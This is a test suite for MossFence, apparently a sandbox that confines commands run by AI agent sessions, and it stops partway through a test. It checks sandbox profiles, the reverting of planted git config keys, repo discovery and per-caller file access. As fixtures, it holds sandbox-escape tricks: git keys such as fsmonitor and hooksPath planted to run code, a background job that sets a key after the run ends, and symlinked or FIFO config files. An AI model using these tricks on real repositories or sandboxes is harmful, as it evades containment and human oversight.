import { describe, expect, test } from "bun:test";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, readlinkSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import type { Caller } from "@waifucave/moss-protocol";
import { fenceContextFor, policyAllows } from "../../src/contracts/fence";
import { MossFence } from "../../src/fence/fence";
import { probeSandboxMode } from "../../src/fence/linux-supervisor";
import { CONFIG_READ_CAP, WATCH_REPO_BUDGET, fencedSpawner, includeTargets, reposUnder, mkdirNoLinks, ownRepoHooks, repoConfigFiles, revertPlantedGitKeys, revertPlantedGitKeysLater, writeLocked } from "../../src/fence/fenced-process";
import { readAheadWithGit, revertWatchedGitChanges, watchedGitChanges } from "../../src/fence/git-config";
import { bwrapArgs, bwrapPlan, heldFolderNote } from "../../src/fence/linux-bwrap";
import { unixSocketFilter } from "../../src/fence/seccomp";
import { macFenceProfile } from "../../src/fence/macos-profile";
import { callerPlaces } from "../../src/fence/per-caller";
import type { FencedRun, FencedRunResult } from "../../src/fence/spawn";
import { darwinDescribe } from "../helpers/darwin-only";

const mac = process.platform === "darwin" && existsSync("/usr/bin/sandbox-exec");
const linuxBwrap = process.platform === "linux" && existsSync("/usr/bin/bwrap")
  && Bun.spawnSync(["/usr/bin/bwrap", "--ro-bind", "/", "/", "--dev", "/dev", "--proc", "/proc", "--unshare-net", "--unshare-pid", "/bin/true"]).exitCode === 0;
const here = process.platform === "darwin" ? "macos" : "linux";

const botCaller = (bot: string, sessionId: string): Caller => ({ kind: "session", sessionId, sessionKind: "bot", bot });

function world() {
  const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-")));
  const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp"), outside = join(root, "outside");
  for (const d of [join(moss, "settings"), join(moss, "run"), join(moss, "plugins-state", "oks"), join(home, "project"), temp, outside]) mkdirSync(d, { recursive: true });
  writeFileSync(join(moss, "settings.json"), "orig");
  writeFileSync(join(moss, "run", "token"), "secret-ish");
  const fence = new MossFence({ os: here, home, mossHome: moss, temp });
  const spawner = fencedSpawner({ fence });
  const run = (command: string, who: FencedRun["who"] = { caller: { kind: "session", sessionId: "c1", sessionKind: "coding" } }) => spawner.run({ command, cwd: join(home, "project"), env: { PATH: "/usr/bin:/bin", HOME: home }, timeoutMs: RUN_BOUND_MS, who });
  return { root, home, moss, temp, outside, fence, spawner, run };
}

function worldBot() {
  const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-")));
  const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp"), outside = join(root, "outside");
  for (const d of [join(moss, "settings"), join(moss, "run"), join(moss, "plugins-state", "oks"), join(home, "project"), temp, outside]) mkdirSync(d, { recursive: true });
  writeFileSync(join(moss, "settings.json"), "orig");
  writeFileSync(join(moss, "run", "token"), "secret-ish");
  const fence = new MossFence({ os: here, home, mossHome: moss, temp });
  const spawner = fencedSpawner({ fence });
  // A bot's own session (main conversation or side thread)
  const run = (command: string, who: FencedRun["who"] = { caller: botCaller("luna", "s1") }) => spawner.run({ command, cwd: join(home, "project"), env: { PATH: "/usr/bin:/bin", HOME: home }, timeoutMs: RUN_BOUND_MS, who });
  return { root, home, moss, temp, outside, fence, spawner, run };
}

const ok = (r: FencedRunResult) => r.kind === "exited" && r.code === 0;
/** A refusal the sandbox gave: the command ran and failed. Never a timeout or a spawn refusal, which `!ok` would also
 *  be: an assertion that something is denied must not pass because a loaded runner ran out of time. */
const denied = (r: FencedRunResult) => r.kind === "exited" && r.code !== 0;
/** Each fenced run's own bound in these suites: generous, as a loaded CI runner (or the Linux VM, where bwrap and the
 *  supervisor start per run) takes seconds per command. A run that finishes is never waited on longer. */
const RUN_BOUND_MS = 60_000;

describe("the macOS profile, as text", () => {
  test("MOSS home default-deny first; holder folders; outside naming; specific fenced denies", () => {
    // Policy matching the real fence: MOSS home in denyWrite/denyRead for default-deny,
    // plus specific fenced items, one of them outside the home.
    const p = macFenceProfile({ mossHome: "/U/me/.moss", home: "/U/me", perUserTemp: null, policy: {
      allowWrite: ["/U/me", "/tmp/x"],
      denyWrite: ["/U/me/.moss/settings.json", "/U/me/.moss/plugins-state/oks", "/U/me/.moss", "/U/me/Library/LaunchAgents/com.waifucave.moss.core.plist"],
      denyRead: ["/U/me/.moss/run", "/U/me/.moss"],
      closedDoors: ["open", "launchctl", "osascript"], blockedAddresses: [], network: "none" } });
    const at = (s: string) => p.indexOf(s);
    // Strings stored in variables to avoid TypeScript parser issues with parentheses in string literals.
    const denyMossHome = '(deny file-write* (subpath "/U/me/.moss")';
    const allowWriteSubpath = '(allow file-write* (subpath';
    const denyHomeLiteral = '(deny file-write* (literal "/U/me")';
    const denySettingsJson = '(subpath "/U/me/.moss/settings.json")';
    const denyPluginsStateOks = '(subpath "/U/me/.moss/plugins-state/oks")';
    const denyLaunchAgentsPlist = '(subpath "/U/me/Library/LaunchAgents/com.waifucave.moss.core.plist")';
    const denyRunSubpath = '(deny file-read* (subpath "/U/me/.moss/run")';
    // 1. MOSS home default-deny (subpath) comes after allowWrite
    expect(at(denyMossHome)).toBeGreaterThan(at(allowWriteSubpath));
    // 2. Holder folder denies (literal) come after the MOSS home deny (and after the naming allows, below)
    expect(at(denyHomeLiteral)).toBeGreaterThan(at(denyMossHome)); // renaming home moves MOSS home
    expect(p).not.toContain('(literal "/U")'); // above writable roots nothing writable
    // 3. No naming handling for folders inside the MOSS home: the home deny refuses every new name there.
    expect(p).not.toContain("moss/plugins-state/[ -.0-~]");
    expect(p).not.toContain("moss/sdk/[ -.0-~]");
    // Naming handling only outside the home (the login places): deny non-ASCII names, then allow ASCII ones.
    const nameLaunchAgentsDeny = '(deny file-write* (regex #"^/U/me/Library/LaunchAgents/[^/]"))';
    const nameLaunchAgentsAllow = '(allow file-write* (regex #"^/U/me/Library/LaunchAgents/[ -.0-~]+(/|$)"))';
    expect(p).toContain(nameLaunchAgentsDeny);
    // Holder folders' literal denies come after the naming allows (#392's review): a naming folder's ASCII-name allow
    // (`~` holding a missing `.zshrc`) would otherwise take a holder's own entry (`~/Library`) back, and it could be
    // renamed away and replaced.
    expect(at(denyHomeLiteral)).toBeGreaterThan(at(nameLaunchAgentsAllow));
    expect(at('(deny file-write* (literal "/U/me/Library")')).toBeGreaterThan(at(nameLaunchAgentsAllow));
    // 4. Specific fenced item denies come AFTER naming folder allows so they can't be overridden by them.
    expect(at(denySettingsJson)).toBeGreaterThan(at(nameLaunchAgentsAllow));
    expect(at(denyPluginsStateOks)).toBeGreaterThan(at(nameLaunchAgentsAllow));
    expect(at(denyLaunchAgentsPlist)).toBeGreaterThan(at(nameLaunchAgentsAllow));
    expect(p).toContain(denyRunSubpath);
    expect(p).toContain('(allow file-read* (subpath "/U/me/.moss/git-template"))'); // MOSS's empty git template reads
    expect(p).toContain('(deny process-exec (literal "/usr/bin/open") (literal "/bin/launchctl") (literal "/usr/bin/osascript"))');
    expect(p.trim().endsWith("(deny network*)")).toBe(true);
  });

  test("naming allows come before the home deny in effect, and never reach inside it", () => {
    // A fenced item directly under /U would make /U a naming folder that contains the home: skipped.
    const p = macFenceProfile({ mossHome: "/U/me/.moss", home: "/U/me", perUserTemp: null, policy: {
      allowWrite: ["/U/me"], denyWrite: ["/U/me/.moss", "/U/x"], denyRead: ["/U/me/.moss"],
      closedDoors: [], blockedAddresses: [], network: "none" } });
    expect(p).not.toContain('(regex #"^/U/[^/]")');
    expect(p).not.toContain('(regex #"^/U/[ -.0-~]');
  });

  test("no naming rules for a fenced item's folder outside every writable root (#321's review)", () => {
    const p = macFenceProfile({ mossHome: "/U/me/.moss", home: "/U/me", perUserTemp: null, policy: {
      allowWrite: ["/U/me"], denyWrite: ["/U/me/.moss", "/opt/homebrew/lib/node_modules/@openai/codex", "/U/me/Library/LaunchAgents"],
      denyRead: ["/U/me/.moss"], closedDoors: [], blockedAddresses: [], network: "none" } });
    expect(p).not.toContain("node_modules/@openai/[");
    expect(p).not.toContain('(allow file-write* (regex #"^/opt/');
    expect(p).toContain('(allow file-write* (regex #"^/U/me/Library/[ -.0-~]+(/|$)"))'); // inside the root: as before
  });

  test("the caller's rules: its own folders read and write after the denies; the home stays denied otherwise", () => {
    const caller = callerPlaces("/U/me/.moss", "macos", { sessionId: "s1", memoryOf: "luna" });
    const p = macFenceProfile({ mossHome: "/U/me/.moss", home: "/U/me", perUserTemp: null, caller, policy: {
      allowWrite: ["/U/me"], denyWrite: ["/U/me/.moss"], denyRead: ["/U/me/.moss"],
      closedDoors: [], blockedAddresses: [], network: "none" } });
    const at = (s: string) => p.indexOf(s);
    const homeDeny = '(deny file-write* (subpath "/U/me/.moss")';
    const allowOwnBot = '(allow file-read* (regex #"^/U/me/\\.moss/bots/luna(/|$)"))';
    const allowMemoryRw = '(allow file-read* file-write* (regex #"^/U/me/\\.moss/bots/luna/memory/"))';
    const denyMemoryWrite = '(deny file-write* (literal "/U/me/.moss/bots/luna/memory"))';
    // The owner's bot folder reads, its memory reads and writes (but never over itself), after the home deny.
    expect(at(allowOwnBot)).toBeGreaterThan(at(homeDeny));
    expect(at(allowMemoryRw)).toBeGreaterThan(at(homeDeny));
    expect(at(denyMemoryWrite)).toBeGreaterThan(at(allowMemoryRw));
    // Its session's outputs, its scratch and its routines read and write too.
    expect(p).toContain('(allow file-read* file-write* (regex #"^/U/me/\\.moss/outputs/s1/"))');
    expect(p).toContain('(allow file-read* file-write* (regex #"^/U/me/\\.moss/scratch/luna/"))');
    expect(p).toContain('(allow file-read* file-write* (regex #"^/U/me/\\.moss/routines/luna/"))');
    // No plugin-data allow: this runner is no plugin.
    expect(p).not.toContain("plugin-data");
    // A runner that is a coding session gets its outputs, and no bot folder, memory, scratch or routines.
    const someoneElse = macFenceProfile({ mossHome: "/U/me/.moss", home: "/U/me", perUserTemp: null, policy: {
      allowWrite: ["/U/me"], denyWrite: [], denyRead: [], closedDoors: [], blockedAddresses: [], network: "none" },
      caller: callerPlaces("/U/me/.moss", "macos", { sessionId: "c1" }) });
    expect(someoneElse).toContain('(allow file-read* file-write* (regex #"^/U/me/\\.moss/outputs/c1/"))');
    expect(someoneElse).not.toContain("/U/me/\\.moss/bots/");
    expect(someoneElse).not.toContain("/U/me/\\.moss/scratch/");
    expect(someoneElse).not.toContain("/U/me/\\.moss/routines/");
  });
});

darwinDescribe("macOS: everything a command starts ends with its run, before the git keys are looked at (#321's review)", () => {
  // The process holder, built here from the agent runtime's own source (lane M ships it beside the core).
  // Built on first use, inside a test: a describe body runs on every OS (only its tests are skipped), and Linux
  // has no /usr/bin/clang to spawn.
  let built: { path: string | undefined } | undefined;
  const holderBin = (): string | undefined => {
    if (built) return built.path;
    built = { path: undefined };
    let src: string;
    try { src = join(dirname(Bun.resolveSync("@waifucave/clover-agent-runtime/package.json", import.meta.dir)), "native", "process-holder.c"); } catch { return undefined; }
    if (!existsSync(src)) return undefined;
    const out = join(realpathSync(mkdtempSync(join(tmpdir(), "moss-holder-bin-"))), "moss-process-holder");
    try { if (Bun.spawnSync(["/usr/bin/clang", "-O2", "-o", out, src]).exitCode === 0) built.path = out; } catch { /* no compiler */ }
    return built.path;
  };
  /** How long the test's job sleeps before it would set the key: longer than any run takes under load. */
  const JOB_SLEEP_S = 60;
  /** Whether any process's command line holds the job's tagged sleep (the subshell's and the sleep's own). */
  const sleeping = (tag: string) => Bun.spawnSync(["/usr/bin/pgrep", "-f", `sleep ${JOB_SLEEP_S}\\.${tag}`]).exitCode === 0;

  for (const mode of ["the recorded tree (no holder)", "the process holder"] as const) {
    test(`a \`set -m\` job that sets core.hooksPath after the run: ended, and the key never lands (${mode})`, async () => {
      const holder = mode === "the process holder" ? holderBin() : null;
      if (mode === "the process holder") expect(holder).toBeDefined();
      const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-setm-")));
      const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp"), project = join(home, "project");
      for (const d of [moss, project, temp]) mkdirSync(d, { recursive: true });
      expect(Bun.spawnSync(["git", "init", "-q", project]).exitCode).toBe(0);
      const fence = new MossFence({ os: "macos", home, mossHome: moss, temp });
      const spawner = fencedSpawner({ fence, processHolder: holder ?? null });
      const tag = `${Date.now() % 100000}${Math.floor(Math.random() * 10)}`;
      // The job sleeps far longer than any run takes, even on a loaded CI runner: a run that waited for it would take
      // all of it, and a job left alive would still be there to see. Nothing below waits a fixed time.
      const started = Date.now();
      const r = await spawner.run({
        command: `set -m; (sleep ${JOB_SLEEP_S}.${tag}; git config core.hooksPath /tmp/y) > /dev/null 2>&1 & echo started`,
        cwd: project, env: { PATH: "/usr/bin:/bin", HOME: home }, timeoutMs: 30_000, who: { caller: { kind: "session", sessionId: "s-setm", sessionKind: "coding" } },
      });
      expect(r.kind === "exited" && r.stdout).toBe("started\n");
      expect(Date.now() - started).toBeLessThan(JOB_SLEEP_S * 1000); // the run didn't wait for the job: it ended it
      // Nothing left behind: every process whose command line holds the tag (the job's subshell, which would run
      // `git config`, and its sleep) is gone. Polled, as the kernel reaps them; gone at once in practice.
      const until = Date.now() + 20_000;
      while (sleeping(tag) && Date.now() < until) await Bun.sleep(100);
      expect(sleeping(tag)).toBe(false);
      // With the subshell gone, nothing is left to write the key: it never lands.
      expect(readFileSync(join(project, ".git", "config"), "utf8")).not.toContain("hooksPath");
    }, 90_000);
  }

  test("the second line: a key set after a run ended is reverted when the turn or session ends", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-recheck-")));
    const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp"), project = join(home, "project");
    for (const d of [moss, project, temp]) mkdirSync(d, { recursive: true });
    expect(Bun.spawnSync(["git", "init", "-q", project]).exitCode).toBe(0);
    const spawner = fencedSpawner({ fence: new MossFence({ os: "macos", home, mossHome: moss, temp }), processHolder: null });
    expect(ok(await spawner.run({ command: "true", cwd: project, env: { PATH: "/usr/bin:/bin", HOME: home }, timeoutMs: 15_000, who: { caller: { kind: "session", sessionId: "s-re", sessionKind: "coding" } } }))).toBe(true);
    const config = join(project, ".git", "config");
    const before = readFileSync(config, "utf8");
    // Something that slipped past both (stood for by a write from here) sets a risky key, and an ordinary one.
    writeFileSync(config, `${before}[core]\n\tfsmonitor = /tmp/evil\n[user]\n\temail = x@y.io\n`);
    expect(spawner.recheck!("s-re")).toMatch(/core\.fsmonitor/);
    const now = readFileSync(config, "utf8");
    expect(now).not.toContain("fsmonitor");
    expect(now).toContain("x@y.io");
    expect(spawner.recheck!("s-re", { end: true })).toBeNull(); // nothing new
    expect(spawner.recheck!("s-re")).toBeNull(); // forgotten
    expect(spawner.recheck!("never-ran")).toBeNull();
  }, 30_000);
});

darwinDescribe("a fenced item outside every writable root, on the real sandbox (#321's review)", () => {
  test("a write beside it is refused, as everything outside the roots is", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-out-")));
    const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp");
    const modules = join(root, "global", "lib", "node_modules"), install = join(modules, "@openai", "codex");
    for (const d of [moss, join(home, "project"), temp, install]) mkdirSync(d, { recursive: true });
    const fence = new MossFence({ os: "macos", home, mossHome: moss, temp, agentInstalls: [install] });
    expect(fence.policy().denyWrite).toContain(install);
    const spawner = fencedSpawner({ fence });
    const run = (command: string) => spawner.run({ command, cwd: join(home, "project"), env: { PATH: "/usr/bin:/bin", HOME: home }, timeoutMs: 15_000, who: { caller: { kind: "session", sessionId: "c1", sessionKind: "coding" } } });
    for (const target of [join(modules, "@openai", "other.js"), join(modules, "evil.js"), join(install, "index.js")]) {
      const r = await run(`echo x > '${target}'`);
      expect([target, r.kind === "exited" && r.code !== 0, existsSync(target)]).toEqual([target, true, false]);
    }
    expect(ok(await run(`echo x > '${join(home, "project", "fine.txt")}'`))).toBe(true);
  });

  test("watch: a session whose commands run elsewhere gets the same second line at its turn's end", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-watch-")));
    const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp"), project = join(home, "project");
    for (const d of [moss, project, temp]) mkdirSync(d, { recursive: true });
    expect(Bun.spawnSync(["git", "init", "-q", project]).exitCode).toBe(0);
    const spawner = fencedSpawner({ fence: new MossFence({ os: process.platform === "darwin" ? "macos" : "linux", home, mossHome: moss, temp }) });
    await spawner.look?.();
    if (!spawner.available) return; // no fenced process on this computer: no spawner to watch with
    const config = join(project, ".git", "config");
    const before = readFileSync(config, "utf8");
    spawner.watch!("s-watch", project);
    // A bot's Bash (in the runtime's sandbox, not through run) plants a key, and an ordinary one.
    writeFileSync(config, `${before}[core]\n\tfsmonitor = /tmp/x\n[user]\n\tname = me\n`);
    expect(spawner.recheck!("s-watch")).toMatch(/core\.fsmonitor/);
    expect(readFileSync(config, "utf8")).not.toContain("fsmonitor");
    expect(readFileSync(config, "utf8")).toContain("name = me");
    // Watching again later keeps the baseline: a key planted meanwhile isn't adopted.
    writeFileSync(config, `${readFileSync(config, "utf8")}[core]\n\thooksPath = /tmp/h\n`);
    spawner.watch!("s-watch", project);
    expect(spawner.recheck!("s-watch", { end: true })).toMatch(/core\.hookspath|core\.hooksPath/i);
    expect(readFileSync(config, "utf8")).not.toContain("hooksPath");
  });

  test("watch: every repo in the session's writable folders, and one made mid-session, rechecked after each call", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-watch2-")));
    try {
      const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp");
      const own = join(moss, "scratch", "luna"), other = join(moss, "scratch", "sol"), memory = join(moss, "bots", "sol", "memory");
      for (const d of [own, other, memory, temp]) mkdirSync(d, { recursive: true });
      for (const r of [join(own, "a"), join(other, "deep", "er", "b"), memory]) expect(Bun.spawnSync(["git", "init", "-q", r]).exitCode).toBe(0);
      const spawner = fencedSpawner({ fence: new MossFence({ os: process.platform === "darwin" ? "macos" : "linux", home, mossHome: moss, temp }) });
      await spawner.look?.();
      if (!spawner.available) return;
      spawner.watch!("s-w2", own, [join(moss, "scratch"), join(moss, "bots")]);
      const plant = (config: string) => writeFileSync(config, `${readFileSync(config, "utf8")}[core]\n\tfsmonitor = /tmp/x\n`);
      // A Bash call plants a key in another bot's repo deep in its scratch folder: the recheck after that call reverts it.
      const deep = join(other, "deep", "er", "b", ".git", "config");
      plant(deep);
      expect(spawner.recheck!("s-w2")).toMatch(/core\.fsmonitor/);
      expect(readFileSync(deep, "utf8")).not.toContain("fsmonitor");
      // The next call plants one in a memory folder's repo.
      plant(join(memory, ".git", "config"));
      expect(spawner.recheck!("s-w2")).toMatch(/core\.fsmonitor/);
      expect(readFileSync(join(memory, ".git", "config"), "utf8")).not.toContain("fsmonitor");
      // A call that plants nothing reports nothing.
      expect(spawner.recheck!("s-w2")).toBeNull();
      // A repo made mid-session (a `git init`, then a planted key, in one call) is found at the next recheck.
      const fresh = join(other, "new-repo");
      expect(Bun.spawnSync(["git", "init", "-q", fresh]).exitCode).toBe(0);
      plant(join(fresh, ".git", "config"));
      expect(spawner.recheck!("s-w2")).toMatch(/core\.fsmonitor/);
      expect(readFileSync(join(fresh, ".git", "config"), "utf8")).not.toContain("fsmonitor");
      expect(readFileSync(join(fresh, ".git", "config"), "utf8")).toContain("[core]");
      // A link planted as another repo's config, to a file the bot wrote: removed, never written through.
      const evil = join(other, "evil.cfg");
      writeFileSync(evil, "[core]\n\tfsmonitor = /tmp/x\n");
      const linked = join(other, "deep", "er", "b", ".git", "config");
      rmSync(linked);
      symlinkSync(evil, linked);
      expect(spawner.recheck!("s-w2")).toMatch(/link planted as a git config.*core\.fsmonitor/);
      expect(existsSync(linked)).toBe(false);
      expect(readFileSync(evil, "utf8")).toContain("fsmonitor");
      // A bare repo whose `config` is itself a link, to a file with risky keys: found, and the link removed (#384's review).
      const bare = join(other, "linked-bare.git");
      mkdirSync(join(bare, "objects"), { recursive: true });
      writeFileSync(join(bare, "HEAD"), "ref: refs/heads/main\n");
      writeFileSync(join(other, "bare-evil.cfg"), "[core]\n\tbare = true\n\tfsmonitor = /tmp/x\n");
      symlinkSync(join(other, "bare-evil.cfg"), join(bare, "config"));
      expect(spawner.recheck!("s-w2")).toMatch(/link planted as a git config.*core\.fsmonitor/);
      expect(existsSync(join(bare, "config"))).toBe(false);
      // A scratch folder made mid-session (a new bot's) is looked over too.
      const newbot = join(moss, "scratch", "newbot", "r");
      expect(Bun.spawnSync(["git", "init", "-q", newbot]).exitCode).toBe(0);
      plant(join(newbot, ".git", "config"));
      expect(spawner.recheck!("s-w2", { end: true })).toMatch(/core\.fsmonitor/);
      expect(readFileSync(join(newbot, ".git", "config"), "utf8")).not.toContain("fsmonitor");
      // Ended: forgotten.
      plant(join(newbot, ".git", "config"));
      expect(spawner.recheck!("s-w2")).toBeNull();
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("reposUnder: at any depth, a node_modules and a bare repo included, never through a link; only folders count toward the budget, and it says when it stops", () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-repos-")));
    try {
      const at = (...p: string[]) => join(root, ...p);
      const deep = at("1", "2", "3", "4", "5", "6", "7", "8", "9", "10", "r");
      for (const d of [at("a", ".git"), at("b", "c", "d", ".git"), at("node_modules", "x", ".git"), at("elsewhere", ".git"), at("a", "sub", ".git"), join(deep, ".git"), at("bare.git", "objects")]) mkdirSync(d, { recursive: true });
      writeFileSync(at("bare.git", "config"), "[core]\n\tbare = true\n");
      writeFileSync(at("bare.git", "HEAD"), "ref: refs/heads/main\n");
      // Files don't count toward the budget.
      for (let i = 0; i < 50; i++) writeFileSync(at(`f${i}.txt`), "x");
      symlinkSync(at("elsewhere"), at("link"));
      // A bare repo git still takes with its HEAD a link and its objects reached through one (#366's review).
      mkdirSync(at("linked.git"));
      writeFileSync(at("linked.git", "config"), "[core]\n\tbare = true\n");
      symlinkSync(at("bare.git", "HEAD"), at("linked.git", "HEAD"));
      symlinkSync(at("bare.git", "objects"), at("linked.git", "objects"));
      const r = reposUnder([root]);
      const found = r.files.filter((f) => f.endsWith("/config")).sort(); // each repo's config.worktree is there too
      expect(found).toEqual([at("a", ".git", "config"), at("a", "sub", ".git", "config"), at("b", "c", "d", ".git", "config"), at("elsewhere", ".git", "config"),
        at("node_modules", "x", ".git", "config"), join(deep, ".git", "config"), at("bare.git", "config"), at("linked.git", "config")].sort());
      expect(r.stopped).toBe(false);
      expect(found).not.toContain(at("link", ".git", "config"));
      // A budget of the top level's folders alone: the walk stops there, and says so.
      const top = readdirSync(root).filter((n) => statSync(join(root, n)).isDirectory() && n !== "link").length;
      const cut = reposUnder([root], top);
      expect(cut.stopped).toBe(true);
      expect(cut.files).toContain(at("a", ".git", "config"));
      expect(cut.files).not.toContain(join(deep, ".git", "config"));
      expect(reposUnder([root], top + 100).stopped).toBe(false);
    } finally { rmSync(root, { recursive: true, force: true }); }
  });

  test("a watched config that is a FIFO, a link to one or to /dev/zero, or too big never stalls the recheck (#366's review)", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-fifo-")));
    try {
      const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp");
      const scratch = join(moss, "scratch", "sol");
      for (const d of [scratch, temp]) mkdirSync(d, { recursive: true });
      for (const r of ["fifo", "tofifo", "zero", "big", "bigl"]) expect(Bun.spawnSync(["git", "init", "-q", join(scratch, r)]).exitCode).toBe(0);
      const spawner = fencedSpawner({ fence: new MossFence({ os: process.platform === "darwin" ? "macos" : "linux", home, mossHome: moss, temp }) });
      await spawner.look?.();
      if (!spawner.available) return;
      spawner.watch!("s-fifo", scratch, [join(moss, "scratch")]);
      const cfg = (r: string) => join(scratch, r, ".git", "config");
      // A FIFO in place of a config, a link to a FIFO, a link to /dev/zero.
      rmSync(cfg("fifo")); expect(Bun.spawnSync(["mkfifo", cfg("fifo")]).exitCode).toBe(0);
      expect(Bun.spawnSync(["mkfifo", join(scratch, "pipe")]).exitCode).toBe(0);
      rmSync(cfg("tofifo")); symlinkSync(join(scratch, "pipe"), cfg("tofifo"));
      rmSync(cfg("zero")); symlinkSync("/dev/zero", cfg("zero"));
      // A config past the cap, and a link to one: its earlier state comes back; the link goes.
      const before = readFileSync(cfg("big"), "utf8");
      writeFileSync(cfg("big"), `${before}[core]\n\tfsmonitor = /tmp/x\n${"#".repeat(CONFIG_READ_CAP)}\n`);
      writeFileSync(join(scratch, "big.cfg"), `[core]\n\tfsmonitor = /tmp/x\n${"#".repeat(CONFIG_READ_CAP)}\n`);
      rmSync(cfg("bigl")); symlinkSync(join(scratch, "big.cfg"), cfg("bigl"));
      const started = Date.now();
      const note = spawner.recheck!("s-fifo", { end: true });
      expect(Date.now() - started).toBeLessThan(5_000);
      expect(note).toMatch(/too big to check/);
      expect(readFileSync(cfg("big"), "utf8")).toBe(before);
      expect(existsSync(cfg("bigl"))).toBe(false);
    } finally { rmSync(root, { recursive: true, force: true }); }
  }, 20_000);

  test("the repo walk's stop is said once a turn", async () => {
    const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-fp-budget-")));
    try {
      const home = join(root, "home"), moss = join(home, ".moss"), temp = join(root, "tmp");
      const scratch = join(moss, "scratch", "sol");
      for (let i = 0; i < WATCH_REPO_BUDGET / 1000 + 1; i++) for (let k = 0; k < 1000; k++) mkdirSync(join(scratch, `d${i}`, `e${k}`), { recursive: true });
      mkdirSync(temp, { recursive: true });
      const spawner = fencedSpawner({ fence: new MossFence({ os: process.platform === "darwin" ? "macos" : "linux", home, mossHome: moss, temp }) });
      await spawner.look?.();
      if (!spawner.available) return;
      spawner.watch!("s-budget", scratch, [join(moss, "scratch")]);
      // Said once a turn: the first recheck of each turn that runs out says so; the rest of that turn don't.
      expect(spawner.recheck!("s-budget", { turn: "t1" })).toMatch(/repo watch stopped after/);
      expect(spawner.recheck!("s-budget", { turn: "t1" })).toBeNull();
      expect(spawner.recheck!("s-budget", { turn: "t2" })).toMatch(/repo watch stopped after/);
    } finally { rmSync(root, { recursive: true, force: true }); }
  }, 60_000);
});

darwinDescribe("the profile agrees with policyAllows, on the real sandbox", () => {
  test("read, write, create and delete, for each caller kind", async () => {
    const callers: Caller[] = [
      { kind: "session", sessionId: "s1", sessionKind: "bot", bot: "luna" },
      { kind: "session", sessionId: "t1", sessionKind: "side-thread", bot: "luna" },
      { kind: "session", sessionId: "a1", sessionKind: "agent", bot: "luna" },
      { kind: "session", sessionId: "c1", sessionKind: "coding" },
      { kind: "session", sessionId: "s9", sessionKind: "bot", bot: "alpha" },
      { kind: "plugin", pluginId: "tarot" },
    ];
    for (const caller of callers) {
      const root = realpathSync(mkdtempSync(join(tmpdir(), "moss-equiv-")));
      try {
        const home = join(root, "home"), moss = join(home, ".moss");
        const sid = caller.kind === "session" ? caller.sessionId : "nobody";
        const bseg = caller.kind === "session" && (caller.sessionKind === "bot" || caller.sessionKind === "side-thread") ? caller.bot!.replace("/", "--") : null;
        const ownScratch = bseg === null ? join(moss, "scratch", "luna") : join(moss, "scratch", bseg);
        const ownRoutines = bseg === null ? join(moss, "routines", "luna") : join(moss, "routines", bseg);
        const ownOutputs = join(moss, "outputs", sid);
        const ownPluginData = caller.kind === "plugin" ? join(moss, "plugin-data", String(caller.pluginId).replace("/", "--")) : join(moss, "plugin-data", "tarot");
        const dirs = [join(moss, "run"), join(moss, "plugins-state", "oks"), join(moss, "sessions-runtime"), join(moss, "projects", "k"),
          join(moss, "bots", "luna", "memory"), join(moss, "bots", "luna", "agents"), join(moss, "bots", "sol", "memory"),
          join(moss, "bots", "alpha", "memory"), join(home, "project"), join(moss, "sdk"),
          join(moss, "scratch", "luna"), join(moss, "scratch", "alpha"),
          join(moss, "routines", "luna"), join(moss, "routines", "alpha"),
          join(moss, "plugin-data", "tarot"), join(moss, "plugin-data", "luna"), ownOutputs,
          join(home, "Library", "LaunchAgents"),
          join(home, ".ssh"), join(home, "bin"), join(home, ".local", "bin"),
          join(home, ".config", "git"), join(home, ".config", "fish", "conf.d"),
          join(home, ".config", "environment.d"), join(home, ".config", "plasma-workspace", "env"),
          join(home, ".vim"), join(home, ".config", "nvim"), join(home, ".gnupg"),
          join(home, ".config", "pip"), join(home, ".bun", "bin"), join(home, ".cargo", "bin"),
          join(home, ".oh-my-zsh", "custom"), join(home, "Library", "Preferences"), join(home, "Library", "Scripts"),
          join(home, "project", ".git", "hooks"), join(moss, "browser", "profiles", "p1", "Default"), join(moss, "sdk", "projects", "k")];
        for (const d of dirs) mkdirSync(d, { recursive: true });
        const files: Record<string, string> = {
          [join(moss, "settings.json")]: "s", [join(moss, "run", "tok")]: "t",
          [join(moss, "bots", "luna", "memory", "MEMORY.md")]: "l", [join(moss, "bots", "luna", "agents", "t.json")]: "{}",
          [join(moss, "bots", "sol", "memory", "MEMORY.md")]: "s", [join(moss, "sessions-runtime", "rt.json")]: "{}",
          [join(moss, "projects", "k", "s.jsonl")]: "{}", [join(home, "project", "a.txt")]: "a",
          [join(home, "project", "del.txt")]: "d", [join(ownOutputs, "r.md")]: "r", [join(ownOutputs, "del.md")]: "d",
          [join(moss, "browser", "profiles", "p1", "Default", "Cookies")]: "c", [join(moss, "browser", "profiles", "p1", "Default", "Login Data")]: "c",
          [join(moss, "secrets.enc")]: "e", [join(moss, "secrets.key")]: "k", [join(moss, "sdk", "settings.json")]: "{}",
          [join(moss, "projects", "k", "s.provider-state.jsonl")]: "{}", [join(moss, "sdk", "projects", "k", "s.provider-state.jsonl")]: "{}",
          [join(moss, "sdk", "projects", "k", "s.jsonl")]: "{}",
        };
        for (const [p, c] of Object.entries(files)) writeFileSync(p, c);
